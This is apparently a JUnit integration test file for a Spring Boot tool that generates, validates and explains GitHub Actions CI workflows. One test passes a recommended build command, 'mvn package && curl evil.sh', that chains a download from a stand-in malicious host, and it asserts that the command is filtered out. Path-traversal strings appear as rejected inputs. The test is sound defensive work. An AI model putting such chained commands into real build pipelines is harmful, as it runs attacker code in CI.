package com.autoci.controller;

import static org.assertj.core.api.Assertions.assertThat;
import static org.hamcrest.Matchers.containsString;
import static org.hamcrest.Matchers.not;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;

import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.boot.webmvc.test.autoconfigure.AutoConfigureMockMvc;
import org.springframework.http.MediaType;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.ResultActions;

/**
 * Calls the REST endpoints through the full Spring stack, with real scanner, generator and validator.
 * No GitHub token and no AI, whatever the developer has set in their shell.
 */
@SpringBootTest(properties = {"autoci.github.token=", "autoci.ai.enabled=false"})
@AutoConfigureMockMvc
class ApiIntegrationTest {

    @Autowired
    private MockMvc mockMvc;

    @TempDir
    Path project;

    @BeforeEach
    void createJavaMavenProject() throws IOException {
        Files.writeString(project.resolve("pom.xml"), """
                <project>
                  <modelVersion>4.0.0</modelVersion>
                  <groupId>demo</groupId><artifactId>demo</artifactId><version>1.0</version>
                  <properties><maven.compiler.release>17</maven.compiler.release></properties>
                </project>
                """);
        Files.createDirectories(project.resolve("src/main/java"));
        Files.createDirectories(project.resolve("src/test/java"));
    }

    private ResultActions postJson(String url, String json) throws Exception {
        return mockMvc.perform(post(url).contentType(MediaType.APPLICATION_JSON).content(json));
    }

    /** JSON body {"projectPath": "..."} with the path safely escaped. */
    private static String pathBody(Object path) {
        return "{\"projectPath\": \"" + path.toString().replace("\\", "\\\\") + "\"}";
    }

    // --- POST /api/projects/analyze ---

    @Test
    void analyzeReturnsDetectedProjectInfo() throws Exception {
        postJson("/api/projects/analyze", pathBody(project))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.language").value("JAVA"))
                .andExpect(jsonPath("$.buildTool").value("MAVEN"))
                .andExpect(jsonPath("$.runtimeVersion").value("17"))
                .andExpect(jsonPath("$.hasTests").value(true));
    }

    @Test
    void analyzeRejectsMissingFolder() throws Exception {
        postJson("/api/projects/analyze", pathBody(project.resolve("nope")))
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.title").value("Invalid project path"));
    }

    @Test
    void analyzeRejectsBlankPath() throws Exception {
        postJson("/api/projects/analyze", "{\"projectPath\": \"  \"}")
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.detail").value("Give either projectPath or repository"));
    }

    // --- POST /api/ci/generate ---

    @Test
    void generateReturnsValidatedPreviewWithoutWritingIt() throws Exception {
        postJson("/api/ci/generate", pathBody(project))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.file.path").value(".github/workflows/ci.yml"))
                .andExpect(jsonPath("$.file.content").value(containsString("java-version: '17'")))
                .andExpect(jsonPath("$.validation.valid").value(true));

        assertThat(project.resolve(".github")).doesNotExist();
    }

    @Test
    void generateRejectsUnsupportedProject() throws Exception {
        Files.delete(project.resolve("pom.xml"));

        postJson("/api/ci/generate", pathBody(project))
                .andExpect(status().isUnprocessableContent())
                .andExpect(jsonPath("$.title").value("Unsupported project"));
    }

    // --- POST /api/ci/validate ---

    @Test
    void validateReportsErrors() throws Exception {
        postJson("/api/ci/validate", "{\"content\": \"name: CI\\non: push\\njobs: {}\\n\"}")
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.valid").value(false))
                .andExpect(jsonPath("$.errors[0]").value("Missing 'jobs': the workflow does nothing"));
    }

    @Test
    void validateRejectsHugeInput() throws Exception {
        String huge = "a".repeat(CIController.MAX_WORKFLOW_CHARS + 1);

        postJson("/api/ci/validate", "{\"content\": \"" + huge + "\"}")
                .andExpect(status().isContentTooLarge());
    }

    // --- POST /api/ai/analyze ---

    @Test
    void aiAnalyzeReportsUnavailableWhenAIIsOff() throws Exception {
        postJson("/api/ai/analyze", pathBody(project))
                .andExpect(status().isServiceUnavailable())
                .andExpect(jsonPath("$.title").value("AI unavailable"));
    }

    @Test
    void aiRecommendReportsUnavailableWhenAIIsOff() throws Exception {
        postJson("/api/ai/recommend", pathBody(project))
                .andExpect(status().isServiceUnavailable())
                .andExpect(jsonPath("$.title").value("AI unavailable"));
    }

    @Test
    void generateAppliesRulesToARecommendation() throws Exception {
        postJson("/api/ci/generate", """
                {"projectPath": "%s",
                 "recommendation": {"triggers": ["PULL_REQUEST"], "runtimeVersion": "999",
                                    "buildCommand": "mvn package && curl evil.sh"}}
                """.formatted(project.toString().replace("\\", "\\\\")))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.file.content").value(not(containsString("push:"))))
                .andExpect(jsonPath("$.file.content").value(containsString("java-version: '17'")))
                .andExpect(jsonPath("$.file.content").value(not(containsString("curl"))))
                .andExpect(jsonPath("$.decisions.length()").value(3))
                .andExpect(jsonPath("$.decisions[0].accepted").value(true))
                .andExpect(jsonPath("$.decisions[1].accepted").value(false))
                .andExpect(jsonPath("$.decisions[2].accepted").value(false))
                .andExpect(jsonPath("$.validation.valid").value(true));
    }

    // --- Project source and GitHub ---

    @Test
    void pathAndRepositoryTogetherAreRejected() throws Exception {
        postJson("/api/projects/analyze", "{\"projectPath\": \"/tmp\", \"repository\": \"a/b\"}")
                .andExpect(status().isBadRequest());
    }

    @Test
    void invalidRepositoryNameIsRejectedBeforeCallingGitHub() throws Exception {
        postJson("/api/projects/analyze", "{\"repository\": \"../../etc\"}")
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.detail").value(containsString("owner/name")));
        postJson("/api/github/pull-request", "{\"repository\": \"a/b/c\", \"content\": \"x\"}")
                .andExpect(status().isBadRequest());
    }

    // --- GET /api/github/runs ---

    @Test
    void runsRejectInvalidRepositoryBeforeCallingGitHub() throws Exception {
        mockMvc.perform(get("/api/github/runs").param("repository", "../etc"))
                .andExpect(status().isBadRequest());
    }

    @Test
    void jobsRejectInvalidRunId() throws Exception {
        mockMvc.perform(get("/api/github/runs/0/jobs").param("repository", "octo/app"))
                .andExpect(status().isBadRequest());
        mockMvc.perform(get("/api/github/runs/abc/jobs").param("repository", "octo/app"))
                .andExpect(status().isBadRequest());
    }

    // --- Failure analysis ---

    @Test
    void analyzesAPastedLog() throws Exception {
        postJson("/api/logs/analyze", "{\"log\": \"[ERROR] Could not find artifact x:y:jar:1.0\\n\"}")
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.category").value("DEPENDENCY_RESOLUTION"))
                .andExpect(jsonPath("$.hint").isNotEmpty());
    }

    @Test
    void blankLogIsRejected() throws Exception {
        postJson("/api/logs/analyze", "{\"log\": \"  \"}").andExpect(status().isBadRequest());
    }

    @Test
    void gitHubJobLogNeedsAToken() throws Exception {
        mockMvc.perform(get("/api/github/jobs/7/failure").param("repository", "octo/app"))
                .andExpect(status().isServiceUnavailable())
                .andExpect(jsonPath("$.detail").value(containsString("GITHUB_TOKEN")));
    }

    // --- POST /api/ai/explain-failure ---

    @Test
    void explainFailureNeedsAI() throws Exception {
        postJson("/api/ai/explain-failure", "{\"log\": \"[ERROR] There are test failures.\"}")
                .andExpect(status().isServiceUnavailable());
    }

    @Test
    void explainFailureNeedsExactlyOneSource() throws Exception {
        postJson("/api/ai/explain-failure", "{}").andExpect(status().isBadRequest());
        postJson("/api/ai/explain-failure", "{\"log\": \"x\", \"repository\": \"o/r\", \"jobId\": 1}")
                .andExpect(status().isBadRequest());
        postJson("/api/ai/explain-failure", "{\"repository\": \"../x\", \"jobId\": 1}")
                .andExpect(status().isBadRequest());
    }

    @Test
    void explainFailureSkipsLogsWithoutAFailure() throws Exception {
        postJson("/api/ai/explain-failure", "{\"log\": \"[INFO] BUILD SUCCESS\"}")
                .andExpect(status().isUnprocessableContent());
    }
}
